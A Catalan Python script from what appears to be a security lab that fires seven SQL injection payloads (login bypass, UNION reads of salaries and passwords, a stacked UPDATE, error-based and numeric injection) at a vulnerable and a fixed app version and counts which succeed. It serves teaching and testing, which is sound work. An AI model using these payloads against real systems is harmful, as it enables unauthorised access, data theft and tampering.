"""ataca.py — prova els mateixos atacs contra les dues versions.   Ús: python3 ataca.py 8081 | 8082
Només contra el teu laboratori. Codi de sortida: nombre d'atacs que han funcionat."""
import os
import secrets
import sys
import urllib.error
import urllib.parse
import urllib.request

BASE = f"http://{os.environ.get('APP_HOST', '127.0.0.1')}:{int(sys.argv[1])}"

MARCA = f"PIRATA-{secrets.token_hex(3)}"          # diferent cada vegada: no es confon amb un atac anterior


def demana(ruta, **dades):
    try:
        with urllib.request.urlopen(f"{BASE}{ruta}?{urllib.parse.urlencode(dades)}", timeout=15) as r:
            return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()


ATACS = [
    ("Entrar sense contrasenya", "/entra", {"usuari": "anna.puig' -- ", "clau": ""}, lambda c, t: c == 200),
    ("Llegir els sous amb UNION", "/cerca", {"q": "x%' UNION SELECT id, nom, sou::text FROM empleats -- "}, lambda c, t: "4200" in t),
    ("Llegir les contrasenyes", "/cerca", {"q": "x%' UNION SELECT 1, usuari, clau FROM comptes_insegurs -- "}, lambda c, t: "Tardor2026" in t),
    ("Modificar dades amb una segona ordre", "/cerca", {"q": f"x'; UPDATE tiquets SET assumpte = '{MARCA}' WHERE id = 9; SELECT 1, 'fet', 'fet' -- "},
     lambda c, t: MARCA in demana("/tiquet", id="9")[1]),
    ("Injectar per l'ordre", "/cerca", {"q": "", "ordre": "(SELECT CASE WHEN (SELECT sou FROM empleats WHERE id = 1) > 4000 THEN 1/0 ELSE 1 END)"},
     lambda c, t: "division by zero" in t),
    ("Injectar en un número", "/tiquet", {"id": "0 OR TRUE"}, lambda c, t: c == 200 and "VPN" in t),
    ("Veure l'error i la consulta", "/cerca", {"q": "'"}, lambda c, t: "SELECT" in t),
]
fets = 0
for nom, ruta, dades, ha_funcionat in ATACS:
    try:
        funciona = ha_funcionat(*demana(ruta, **dades))
    except OSError as e:
        sys.exit(f"No puc connectar amb {BASE}: {e}")
    fets += funciona
    print(f"{'✖ HA FUNCIONAT' if funciona else '✔ aturat      '}  {nom}")
print(f"\n{fets} de {len(ATACS)} atacs han funcionat")
sys.exit(fets)
